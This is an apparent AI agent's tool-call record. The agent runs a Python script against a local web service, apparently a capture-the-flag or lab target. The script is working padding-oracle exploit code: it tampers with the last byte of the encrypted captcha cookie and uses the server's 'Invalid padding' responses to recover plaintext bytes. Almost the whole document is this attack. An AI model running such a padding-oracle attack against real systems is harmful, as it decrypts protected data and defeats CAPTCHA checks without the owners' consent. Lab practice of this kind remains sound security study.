# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.error, http.cookiejar, base64, urllib.parse, re\n\nBASE = 'http://127.0.0.1:32883/'\ncj = http.cookiejar.CookieJar()\nop = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\nhtml = op.open(BASE, timeout=10).read().decode()\ncsrf = re.search(r'name=\"csrf_token\"[^\u003e]*value=\"([^\"]+)\"', html).group(1)\ncap = next(c.value for c in cj if c.name == 'captcha')\nraw = bytearray(base64.b64decode(cap))\nblocks = [bytes(raw[0:16]), bytes(raw[16:32])]\n\ndef oracle(capcookie):\n    data = urllib.parse.urlencode({'csrf_token': csrf, 'username':'tester','captcha':'AAAA'}).encode()\n    req = urllib.request.Request(BASE, data=data, method='POST')\n    req.add_header('Cookie', 'captcha=' + capcookie)\n    try:\n        rr = op.open(req, timeout=10)\n        b = rr.read().decode(); st = rr.status\n    except urllib.error.HTTPError as e:\n        st = e.code; b = e.read().decode()\n    return 'Invalid padding' not in b\n\n# collect ALL hits for last byte first\nhits = []\nc1 = bytearray(blocks[0])\nfor g in range(256):\n    c1[15] = g\n    if oracle(base64.b64encode(bytes(c1) + blocks[1]).decode()):\n        hits.append(g)\nprint('all hits for byte15:', [hex(h) for h in hits])\nEOF","timeout":600},"identifier":"oracle_collect_hits"}
```

